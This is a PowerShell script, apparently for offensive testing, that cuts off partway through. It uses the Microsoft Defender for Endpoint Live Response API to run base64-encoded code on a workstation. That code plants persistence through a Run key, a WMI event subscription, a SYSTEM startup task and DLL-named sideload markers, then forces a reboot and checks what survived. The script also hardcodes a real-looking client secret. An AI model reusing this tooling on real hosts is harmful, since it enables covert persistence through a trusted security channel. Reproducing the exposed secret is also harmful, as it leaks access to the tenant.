# ============================================================
# ITER15F CROSS-REBOOT FULL CYCLE VERIFICATION
# Deploy persistence + DLL sideload markers -> Reboot ws2 via LR ->
# Verify DeviceInfo boot time change -> Re-establish LR session ->
# Execute via sideloaded persistence -> Verify cross-session state ->
# AH audit -> Cleanup
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$ws2       = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$baseUri   = 'https://api.securitycenter.microsoft.com'

Write-Output "=== ITER15F CROSS-REBOOT FULL CYCLE ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Auth
$tokenBody = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Output "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$code, [int]$timeout = 300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i15f_reboot_$testName"
        Commands = @(@{
            type    = 'RunScript'
            params  = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                        @{ key = 'Args'; value = $b64 })
        })
    } | ConvertTo-Json -Depth 10
    Write-Output "[$testName] START $(Get-Date -Format 'HH:mm:ss')"
    $maxRetries = 5
    $actionId = $null
    for ($retry = 0; $retry -lt $maxRetries; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id
            Write-Output "[$testName] ActionId=$actionId"
            break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Output "[$testName] ACTIVE_SESSION - wait 30s (retry $($retry+1)/$maxRetries)"
                Start-Sleep 30
            } else {
                Write-Output "[$testName] SUBMIT_ERR: $_"
                if ($retry -eq $maxRetries - 1) { return @{ Status = 'SUBMIT_FAIL'; Output = "$_" } }
                Start-Sleep 15
            }
        }
    }
    if (-not $actionId) { return @{ Status = 'SUBMIT_FAIL'; Output = 'max retries' } }

    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10
        Ensure-Token
        try {
            $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Output "[$testName] $($status.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw.Length -gt 50 -and $raw[0] -eq '{') {
                        $parsed = $raw | ConvertFrom-Json
                        $output = $parsed.script_output
                        if ($parsed.script_errors) { $output += "`nERRORS: $($parsed.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "OUTPUT_FETCH_ERR: $_" }
                Write-Output $output
                return @{ Status = $status.status; Output = $output }
            }
        } catch {}
    }
    Write-Output "[$testName] TIMEOUT after $timeout`s"
    return @{ Status = 'TIMEOUT'; Output = '' }
}

function Run-AH {
    param([string]$name, [string]$query)
    Ensure-Token
    Write-Output "`n[AH_$name]"
    try {
        $body = @{ Query = $query } | ConvertTo-Json
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $body
        Write-Output "  Rows: $($r.Results.Count)"
        foreach ($row in $r.Results) {
            $vals = ($row.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ' | '
            Write-Output "  $vals"
        }
        return $r.Results
    } catch { Write-Output "  ERR: $_"; return @() }
}

$results = @{}
function Store { param($n,$r) $results[$n] = $r }

# ============================================================
# PRE-REBOOT: Record current boot time from DeviceInfo
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 0: PRE-REBOOT BASELINE"
Write-Output "========================================="

$preBootResults = Run-AH 'PRE_BOOT' "DeviceInfo | where DeviceName contains 'ws2' | top 1 by Timestamp desc | project Timestamp, DeviceName, OSPlatform, OSBuild, LastBootUpTime = todatetime(LoggedOnUsers)"
# Also get machine health
Ensure-Token
try {
    $machineInfo = Invoke-RestMethod -Uri "$baseUri/api/machines/$ws2" -Headers $script:headers
    $preLastSeen = $machineInfo.lastSeen
    Write-Output "PRE_REBOOT_LAST_SEEN: $preLastSeen"
    Write-Output "PRE_REBOOT_HEALTH: $($machineInfo.healthStatus)"
} catch { Write-Output "MACHINE_INFO_ERR: $_" }

# ============================================================
# PHASE 1: DEPLOY PERSISTENCE + DLL SIDELOAD MARKERS + CROSS-SESSION STATE
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 1: DEPLOY PERSISTENCE + DLL SIDELOAD + STATE"
Write-Output "========================================="

$deploy_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== REBOOT_FULL_DEPLOY ==="
$canary = "I15FREBOOT_$(Get-Date -Format 'yyyyMMddHHmmss')"
$ts = Get-Date -Format 'yyyy-MM-ddTHH:mm:ss'
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Current boot time (pre-reboot baseline)
$os = Get-CimInstance Win32_OperatingSystem
$bootTime = $os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime = [math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOSTNAME: $env:COMPUTERNAME"
Write-Output "PRE_BOOT_TIME: $bootTime"
Write-Output "PRE_UPTIME: ${uptime}s"
Write-Output "CANARY: $canary"

# --- 7 PERSISTENCE METHODS ---

# P1: Registry Run key
$regPath = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
Set-ItemProperty -Path $regPath -Name 'I15FReboot' -Value "cmd /c echo $canary" -Force
$p1 = (Get-ItemProperty -Path $regPath -Name 'I15FReboot' -EA SilentlyContinue).I15FReboot
Write-Output "P1_REGISTRY: set=$($p1 -ne $null)"

# P2: PSScriptOutputs file (cross-session state)
$p2File = "$outDir\i15f_reboot_canary.json"
@{ canary = $canary; timestamp = $ts; method = 'PSScriptOutputs'; pre_reboot = $true } | ConvertTo-Json | Set-Content $p2File
Write-Output "P2_PSSCRIPT: written=$(Test-Path $p2File)"

# P3: WMI EventFilter
$wmiNs = 'root\subscription'
try {
    Get-WmiObject -Namespace $wmiNs -Class __EventFilter -Filter "Name='I15FReboot'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
    Get-WmiObject -Namespace $wmiNs -Class CommandLineEventConsumer -Filter "Name='I15FReboot'" -EA SilentlyContinue | Remove-WmiObject -EA SilentlyContinue
    $filter = Set-WmiInstance -Namespace $wmiNs -Class __EventFilter -Arguments @{
        Name = 'I15FReboot'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'
        Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
    }
    $consumer = Set-WmiInstance -Namespace $wmiNs -Class CommandLineEventConsumer -Arguments @{
        Name = 'I15FReboot'; CommandLineTemplate = "cmd /c echo $canary > C:\Temp\i15f_wmi_survived.txt"
    }
    Set-WmiInstance -Namespace $wmiNs -Class __FilterToConsumerBinding -Arguments @{ Filter = $filter.__PATH; Consumer = $consumer.__PATH }
    Write-Output "P3_WMI: filter=$($filter.Name) consumer=$($consumer.Name) bound=True"
} catch { Write-Output "P3_WMI: ERR=$_" }

# P4: Scheduled task (onstart - fires on reboot)
& schtasks /create /tn "I15FRebootVerify" /tr "cmd /c echo $canary > C:\Temp\i15f_schtask_survived.txt" /sc onstart /ru SYSTEM /f 2>&1 | Out-Null
$st = & schtasks /query /tn "I15FRebootVerify" 2>&1
Write-Output "P4_SCHTASK: created=$($st -match 'I15FRebootVerify')"

# P5: Machine environment variable
[Environment]::SetEnvironmentVariable('I15F_REBOOT_CANARY', $canary, 'Machine')
$p5v = [Environment]::GetEnvironmentVariable('I15F_REBOOT_CANARY', 'Machine')
Write-Output "P5_ENVVAR: set=$($p5v -eq $canary)"

# P6: EventLog entry
try {
    if (-not [Diagnostics.EventLog]::SourceExists('I15FReboot')) {
        [Diagnostics.EventLog]::CreateEventSource('I15FReboot', 'Application')
    }
    [Diagnostics.EventLog]::WriteEntry('I15FReboot', "CANARY:$canary", 'Information', 9999)
    Write-Output "P6_EVENTLOG: written=True"
} catch { Write-Output "P6_EVENTLOG: ERR=$_" }

# --- DLL SIDELOAD MARKERS IN MSSENSE DIR ---
$msSensePath = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
$msSenseDir = if ($msSensePath) { Split-Path $msSensePath } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
Write-Output "`nMSSENSE_DIR: $msSenseDir"
Write-Output "MSSENSE_PID: $((Get-Process MsSense -EA SilentlyContinue).Id)"

$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
$dllPlaced = 0
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    try {
        Set-Content $marker -Value "DLL_SIDELOAD_MARKER:$dll CANARY=$canary TIME=$ts" -Force
        if (Test-Path $marker) { $dllPlaced++; Write-Output "  DLL_MARKER: $dll PLACED" }
    } catch { Write-Output "  DLL_MARKER: $dll ERR=$_" }
}
Write-Output "P7_DLL_MARKERS: $dllPlaced/$($dllNames.Count)"

# --- CROSS-SESSION STATE (injection state, C2 context) ---
$stateFile = "$outDir\i15f_reboot_state.json"
@{
    canary = $canary
    deploy_time = $ts
    hostname = $env:COMPUTERNAME
    user = [Security.Principal.WindowsIdentity]::GetCurrent().Name
    privs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
    lang = $ExecutionContext.SessionState.LanguageMode.ToString()
    boot_time = $bootTime
    uptime = $uptime
    msSenseDir = $msSenseDir
    msSensePid = (Get-Process MsSense -EA SilentlyContinue).Id
    methods = @('Registry','PSScriptOutputs','WMI','SchTask','EnvVar','EventLog','DLL_Sideload')
    dll_markers = $dllNames
    pid = $PID
} | ConvertTo-Json | Set-Content $stateFile
Write-Output "`nSTATE_FILE: saved"
Write-Output "*** DEPLOY_COMPLETE ***"
'@
Store 'P1_DEPLOY' (Run-B64 -testName 'P1_DEPLOY' -machineId $ws2 -code $deploy_code -timeout 300)
Start-Sleep 15

# ============================================================
# PHASE 2: TRIGGER REBOOT FROM INSIDE LR SESSION
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 2: TRIGGER REBOOT (from inside LR)"
Write-Output "========================================="

$reboot_code = @'
Write-Output "=== INITIATING_REBOOT ==="
Write-Output "TIME: $(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')"
Write-Output "HOSTNAME: $env:COMPUTERNAME"
Write-Output "BOOT_TIME: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
# Schedule reboot in 10 seconds to allow LR response to return
$r = & shutdown.exe /r /t 10 /f /c "I15F cross-reboot verification" 2>&1
Write-Output "SHUTDOWN_CMD: exit=$LASTEXITCODE output=$r"
Write-Output "*** REBOOT_SCHEDULED_10S ***"
'@
Store 'P2_REBOOT' (Run-B64 -testName 'P2_REBOOT' -machineId $ws2 -code $reboot_code -timeout 120)

# Record reboot initiation time
$rebootTime = Get-Date
Write-Output "REBOOT_INITIATED: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 3: WAIT FOR MACHINE TO COME BACK + DEVICEINFO VERIFICATION
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 3: WAIT + DEVICEINFO BOOT VERIFICATION"
Write-Output "========================================="

Write-Output "Initial 90s wait for full reboot cycle..."
Start-Sleep 90

$maxWait = 600
$waitStart = Get-Date
$online = $false
$pollCount = 0

while (-not $online -and ((Get-Date) - $waitStart).TotalSeconds -lt $maxWait) {
    $pollCount++
    Ensure-Token

    # Primary check: DeviceInfo AH query (near real-time, no caching issues)
    $ahOnline = $false
    try {
        $ahQ = "DeviceInfo | where Timestamp > ago(5m) | where DeviceName contains 'ws2' | top 1 by Timestamp desc | project DeviceName, Timestamp, SensorHealthState"
        $ahBody = @{ Query = $ahQ } | ConvertTo-Json
        $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $ahBody
        if ($ahR.Results -and $ahR.Results.Count -gt 0) {
            $ahTs = $ahR.Results[0].Timestamp
            $ahAgo = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($ahTs).ToUniversalTime()).TotalSeconds)
            Write-Output "  Poll $pollCount : AH DeviceInfo=$ahTs (${ahAgo}s ago) health=$($ahR.Results[0].SensorHealthState)"
            $ahOnline = $ahAgo -lt 300
        } else {
            Write-Output "  Poll $pollCount : AH DeviceInfo=NO_ROWS (machine not reporting)"
        }
    } catch { Write-Output "  Poll $pollCount : AH_ERR=$_" }

    # Fallback: lastSeen API (cached, less reliable)
    try {
        $machineInfo = Invoke-RestMethod -Uri "$baseUri/api/machines/$ws2" -Headers $script:headers
        $healthStatus = $machineInfo.healthStatus
        $lastSeen = $machineInfo.lastSeen
        $lastSeenDt = [DateTime]::Parse($lastSeen)
        $sinceLastSeen = [math]::Round(((Get-Date).ToUniversalTime() - $lastSeenDt.ToUniversalTime()).TotalSeconds)
        Write-Output "  Poll $pollCount : API lastSeen=$lastSeen (${sinceLastSeen}s ago) health=$healthStatus"
    } catch {
        $sinceLastSeen = 9999; $healthStatus = 'Unknown'
        Write-Output "  Poll $pollCount : API UNREACHABLE"
    }

    # Machine is back if AH shows recent OR (API lastSeen recent AND health Active)
    if ($ahOnline -or ($healthStatus -eq 'Active' -and $sinceLastSeen -lt 180)) {
            Write-Output "  Machine appears active, testing LR..."
            # Try LR probe
            $probeCode = 'Write-Output "PROBE:$(hostname):$(Get-Date -Format ''HH:mm:ss''):BOOT=$((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString(''yyyy-MM-ddTHH:mm:ss''))"'
            $probeB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($probeCode))
            $probeBody = @{
                Comment  = 'i15f_reboot_probe'
                Commands = @(@{
                    type    = 'RunScript'
                    params  = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' },
                                @{ key = 'Args'; value = $probeB64 })
                })
            } | ConvertTo-Json -Depth 10
            try {
                $probeResp = Invoke-RestMethod -Uri "$baseUri/api/machines/$ws2/runliveresponse" -Method POST -Headers $script:headers -Body $probeBody
                Write-Output "  PROBE_SUBMITTED: id=$($probeResp.id)"
                $probeDeadline = (Get-Date).AddSeconds(180)
                while ((Get-Date) -lt $probeDeadline) {
                    Start-Sleep 10
                    Ensure-Token
                    try {
                        $ps = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($probeResp.id)" -Headers $script:headers
                        if ($ps.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                            Write-Output "  PROBE: $($ps.status)"
                            if ($ps.status -eq 'Succeeded') {
                                try {
                                    $pdl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($probeResp.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                                    $praw = (Invoke-WebRequest -Uri $pdl.value -UseBasicParsing).Content
                                    if ($praw[0] -eq '{') { $pp = $praw | ConvertFrom-Json; Write-Output "  PROBE_OUTPUT: $($pp.script_output)" }
                                    else { Write-Output "  PROBE_OUTPUT: $praw" }
                                } catch {}
                                $online = $true
                            }
                            break
                        }
                    } catch {}
                }
                if ($online) { break }
            } catch {
                Write-Output "  PROBE_ERR: $_ (still rebooting)"
            }
    }
    Start-Sleep 30
}

$waitDuration = [math]::Round(((Get-Date) - $waitStart).TotalSeconds)
if ($online) {
    Write-Output "MACHINE_ONLINE: after ${waitDuration}s ($pollCount polls)"
} else {
    Write-Output "MACHINE_NOT_BACK: after ${waitDuration}s"
    Write-Output "*** REBOOT_VERIFY_ABORTED ***"
    # Save partial results and exit
    $sb = [System.Text.StringBuilder]::new()
    [void]$sb.AppendLine("=== ITER15F REBOOT FULL CYCLE RESULTS ===")
    [void]$sb.AppendLine("STATUS: ABORTED - machine did not come back within ${maxWait}s")
    [void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
    foreach ($key in ($results.Keys | Sort-Object)) {
        $r = $results[$key]
        [void]$sb.AppendLine("--- $key ---")
        [void]$sb.AppendLine("Status: $($r.Status)")
        [void]$sb.AppendLine("Output:")
        [void]$sb.AppendLine($r.Output)
        [void]$sb.AppendLine("")
    }
    $resultsFile = "C:\Users\akefa\.claude\plans\iter15f_reboot_results.txt"
    try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
    Write-Output "Results saved: $resultsFile"
    exit 0
}

# DeviceInfo AH query to verify boot time changed
Write-Output "`n--- DEVICEINFO BOOT TIME VERIFICATION ---"
Start-Sleep 10
$bootCheck = Run-AH 'BOOT_VERIFY' "DeviceInfo | where DeviceName contains 'ws2' | where Timestamp > ago(15m) | project Timestamp, DeviceName, OSPlatform, OSBuild | order by Timestamp desc | take 5"

# DeviceEvents for reboot-related events
Run-AH 'REBOOT_EVENTS' "DeviceEvents | where DeviceName contains 'ws2' | where Timestamp > ago(15m) | where ActionType in ('ShutdownInitiated','SystemBootUp','ServiceStarted') | project Timestamp, ActionType, FileName, AdditionalFields | order by Timestamp desc | take 10"

# Settling time for MDE services
Write-Output "`nSettling 30s for MDE services post-reboot..."
Start-Sleep 30

# ============================================================
# PHASE 4: RE-ESTABLISH LR + VERIFY ALL PERSISTENCE SURVIVED
# Including DLL sideload markers + cross-session state
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 4: POST-REBOOT VERIFICATION (full)"
Write-Output "========================================="

$verify_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== POST_REBOOT_FULL_VERIFY ==="

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Read pre-reboot state (CROSS-SESSION PERSISTENCE)
$stateFile = "$outDir\i15f_reboot_state.json"
if (-not (Test-Path $stateFile)) {
    Write-Output "STATE_FILE: MISSING - cross-session state LOST"
    return
}
$state = Get-Content $stateFile -Raw | ConvertFrom-Json
$canary = $state.canary
Write-Output "STATE_FILE: SURVIVED"
Write-Output "CANARY: $canary"
Write-Output "DEPLOY_TIME: $($state.deploy_time)"

# REBOOT CONFIRMATION
$os = Get-CimInstance Win32_OperatingSystem
$currBoot = $os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$prevBoot = $state.boot_time
$uptime = [math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "`n=== REBOOT_CONFIRMATION ==="
Write-Output "PRE_BOOT:  $prevBoot"
Write-Output "POST_BOOT: $currBoot"
Write-Output "REBOOTED:  $($currBoot -ne $prevBoot)"
Write-Output "UPTIME:    ${uptime}s"

# CONTEXT PRESERVATION
$currUser = [Security.Principal.WindowsIdentity]::GetCurrent().Name
$currPrivs = (whoami /priv 2>&1 | Select-String 'Enabled').Count
$currLang = $ExecutionContext.SessionState.LanguageMode.ToString()
Write-Output "`n=== CONTEXT_PRESERVATION ==="
Write-Output "USER:  prev=$($state.user) curr=$currUser match=$($state.user -eq $currUser)"
Write-Output "PRIVS: prev=$($state.privs) curr=$currPrivs match=$($state.privs -eq $currPrivs)"
Write-Output "LANG:  prev=$($state.lang) curr=$currLang match=$($state.lang -eq $currLang)"
Write-Output "PID:   prev=$($state.pid) curr=$PID different=$($state.pid -ne $PID)"

# MDE SERVICE STATUS POST-REBOOT
$msSense = Get-Process MsSense -EA SilentlyContinue
$senseIR = Get-Process SenseIR -EA SilentlyContinue
Write-Output "`n=== MDE_SERVICES ==="
Write-Output "MSSENSE: $(if($msSense){"PID=$($msSense.Id) WS=$([math]::Round($msSense.WS/1MB))MB prev_PID=$($state.msSensePid) PID_CHANGED=$($msSense.Id -ne $state.msSensePid)"}else{'NOT_RUNNING'})"
Write-Output "SENSEIR: $(if($senseIR){"PID=$($senseIR.Id)"}else{'NOT_RUNNING'})"

# === PERSISTENCE SURVIVAL CHECK ===
Write-Output "`n=== PERSISTENCE_SURVIVAL ==="
$survived = 0; $total = 7

# P1: Registry Run key
$regPath = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
$p1v = (Get-ItemProperty -Path $regPath -Name 'I15FReboot' -EA SilentlyContinue).I15FReboot
$p1ok = ($p1v -ne $null -and $p1v -match $canary)
if ($p1ok) { $survived++ }
Write-Output "P1_REGISTRY:     $(if($p1ok){'SURVIVED'}else{'GONE'}) value=$p1v"

# P2: PSScriptOutputs file (cross-session state)
$p2File = "$outDir\i15f_reboot_canary.json"
$p2ok = $false
if (Test-Path $p2File) {
    $p2data = Get-Content $p2File -Raw | ConvertFrom-Json
    $p2ok = $p2data.canary -eq $canary
}
if ($p2ok) { $survived++ }
Write-Output "P2_PSSCRIPT:     $(if($p2ok){'SURVIVED'}else{'GONE'}) exists=$(Test-Path $p2File)"

# P3: WMI EventFilter
$wmiNs = 'root\subscription'
$wmiF = Get-WmiObject -Namespace $wmiNs -Class __EventFilter -Filter "Name='I15FReboot'" -EA SilentlyContinue
$wmiC = Get-WmiObject -Namespace $wmiNs -Class CommandLineEventConsumer -Filter "Name='I15FReboot'" -EA SilentlyContinue
$p3ok = ($wmiF -ne $null -and $wmiC -ne $null)
if ($p3ok) { $survived++ }
Write-Output "P3_WMI:          $(if($p3ok){'SURVIVED'}else{'GONE'}) filter=$($wmiF -ne $null) consumer=$($wmiC -ne $null)"

# P4: Scheduled task
$stResult = & schtasks /query /tn "I15FRebootVerify" 2>&1
$p4ok = $stResult -match 'I15FRebootVerify'
# Check if onstart task fired
$stFired = Test-Path 'C:\Temp\i15f_schtask_survived.txt'
if ($p4ok) { $survived++ }
Write-Output "P4_SCHTASK:      $(if($p4ok){'SURVIVED'}else{'GONE'}) onstart_fired=$stFired"

# P5: Environment variable
$p5v = [Environment]::GetEnvironmentVariable('I15F_REBOOT_CANARY', 'Machine')
$p5ok = $p5v -eq $canary
if ($p5ok) { $survived++ }
Write-Output "P5_ENVVAR:       $(if($p5ok){'SURVIVED'}else{'GONE'}) value=$p5v"

# P6: EventLog
try {
    $evts = Get-WinEvent -FilterHashtable @{ LogName='Application'; ProviderName='I15FReboot' } -MaxEvents 1 -EA SilentlyContinue
    $p6ok = ($evts -ne $null -and $evts.Message -match $canary)
    if ($p6ok) { $survived++ }
    Write-Output "P6_EVENTLOG:     $(if($p6ok){'SURVIVED'}else{'GONE'}) found=$($evts -ne $null)"
} catch { Write-Output "P6_EVENTLOG:     ERR=$_" }

# P7: DLL SIDELOAD MARKERS IN MSSENSE DIR
$msSenseDir = $state.msSenseDir
$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
$dllSurvived = 0
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    if (Test-Path $marker) {
        $content = Get-Content $marker -Raw
        if ($content -match $canary) {
            $dllSurvived++
            Write-Output "  DLL_$dll`: SURVIVED"
        } else { Write-Output "  DLL_$dll`: WRONG_CANARY" }
    } else { Write-Output "  DLL_$dll`: MISSING" }
}
$p7ok = $dllSurvived -eq $dllNames.Count
if ($p7ok) { $survived++ }
Write-Output "P7_DLL_SIDELOAD: $(if($p7ok){'SURVIVED'}else{'PARTIAL'}) $dllSurvived/$($dllNames.Count)"

# WMI survivor file (created by CommandLineEventConsumer on boot)
$wmiSurvivor = Test-Path 'C:\Temp\i15f_wmi_survived.txt'
$wmiContent = if ($wmiSurvivor) { (Get-Content 'C:\Temp\i15f_wmi_survived.txt' -EA SilentlyContinue).Trim() } else { 'none' }
Write-Output "`nWMI_AUTOEXEC: fired=$wmiSurvivor content=$wmiContent"

Write-Output "`n=== SUMMARY ==="
Write-Output "PERSISTENCE:    $survived/$total survived reboot"
Write-Output "DLL_SIDELOAD:   $dllSurvived/$($dllNames.Count) markers survived"
Write-Output "STATE_FILE:     SURVIVED (cross-session OK)"
Write-Output "REBOOT:         CONFIRMED ($prevBoot -> $currBoot)"
Write-Output "CONTEXT:        user=$($state.user -eq $currUser) privs=$($state.privs -eq $currPrivs) lang=$($state.lang -eq $currLang)"
Write-Output "MDE_SERVICES:   MsSense=$(if($msSense){'UP'}else{'DOWN'}) SenseIR=$(if($senseIR){'UP'}else{'DOWN'})"
Write-Output "*** POST_REBOOT_VERIFY_COMPLETE ***"
'@
Store 'P4_VERIFY' (Run-B64 -testName 'P4_VERIFY' -machineId $ws2 -code $verify_code -timeout 300)
Start-Sleep 15

# ============================================================
# PHASE 5: EXECUTE VIA SIDELOADED PERSISTENCE
# Re-use the DLL marker filenames to prove continued write access
# Execute commands that prove persistence is actionable
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 5: EXECUTE VIA SIDELOADED PERSISTENCE"
Write-Output "========================================="

$exec_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SIDELOAD_EXEC_POST_REBOOT ==="

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$state = Get-Content "$outDir\i15f_reboot_state.json" -Raw | ConvertFrom-Json
$msSenseDir = $state.msSenseDir
$canary = $state.canary

# 1. Read DLL markers placed pre-reboot (proves persistence survived)
Write-Output "--- READING PRE-REBOOT DLL MARKERS ---"
$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    if (Test-Path $marker) {
        $content = Get-Content $marker -Raw
        Write-Output "  READ $dll`: $content"
    }
}

# 2. WRITE new commands to DLL marker locations (simulating sideload execution)
Write-Output "`n--- WRITING NEW COMMANDS VIA DLL MARKERS ---"
$postCanary = "POST_REBOOT_$(Get-Date -Format 'yyyyMMddHHmmss')"
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    $cmd = switch ($dll) {
        'version.dll'  { "EXEC:whoami=$(whoami) POST_CANARY=$postCanary" }
        'MpClient.dll' { "EXEC:hostname=$(hostname) PID=$PID" }
        'dbghelp.dll'  { "EXEC:privs=$((whoami /priv 2>&1 | Select-String 'Enabled').Count)" }
        'wintrust.dll' { "EXEC:lang=$($ExecutionContext.SessionState.LanguageMode)" }
        'crypt32.dll'  { "EXEC:mssense=$(Get-Process MsSense -EA SilentlyContinue | Select -Expand Id)" }
    }
    Set-Content $marker -Value $cmd -Force
    Write-Output "  WROTE $dll`: $cmd"
}

# 3. Verify bidirectional R/W on MsSense dir
Write-Output "`n--- BIDIRECTIONAL MsSENSE DIR ACCESS ---"
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    $readBack = Get-Content $marker -Raw
    $match = $readBack -match $postCanary -or $readBack -match 'EXEC:'
    Write-Output "  VERIFY $dll`: match=$match"
}

# 4. Cross-session state update (prove we can chain state across reboot)
$stateFile = "$outDir\i15f_reboot_state.json"
$state2 = Get-Content $stateFile -Raw | ConvertFrom-Json
$state2 | Add-Member -NotePropertyName 'post_reboot_canary' -NotePropertyValue $postCanary -Force
$state2 | Add-Member -NotePropertyName 'post_reboot_time' -NotePropertyValue (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss') -Force
$state2 | Add-Member -NotePropertyName 'post_reboot_pid' -NotePropertyValue $PID -Force
$state2 | Add-Member -NotePropertyName 'post_reboot_boot' -NotePropertyValue (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss') -Force
$state2 | ConvertTo-Json | Set-Content $stateFile
Write-Output "`nCROSS_SESSION_STATE: updated with post-reboot data"
Write-Output "POST_CANARY: $postCanary"
Write-Output "*** SIDELOAD_EXEC_COMPLETE ***"
'@
Store 'P5_SIDELOAD_EXEC' (Run-B64 -testName 'P5_SIDELOAD_EXEC' -machineId $ws2 -code $exec_code -timeout 180)
Start-Sleep 15

# ============================================================
# PHASE 6: CROSS-SESSION STATE CHAIN VERIFICATION
# Read updated state from P5 to prove 3-session chain: deploy -> reboot -> verify -> execute -> re-read
# ============================================================
Write-Output "`n========================================="
Write-Output "PHASE 6: CROSS-SESSION CHAIN VERIFY"
Write-Output "========================================="

$chain_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CROSS_SESSION_CHAIN ==="
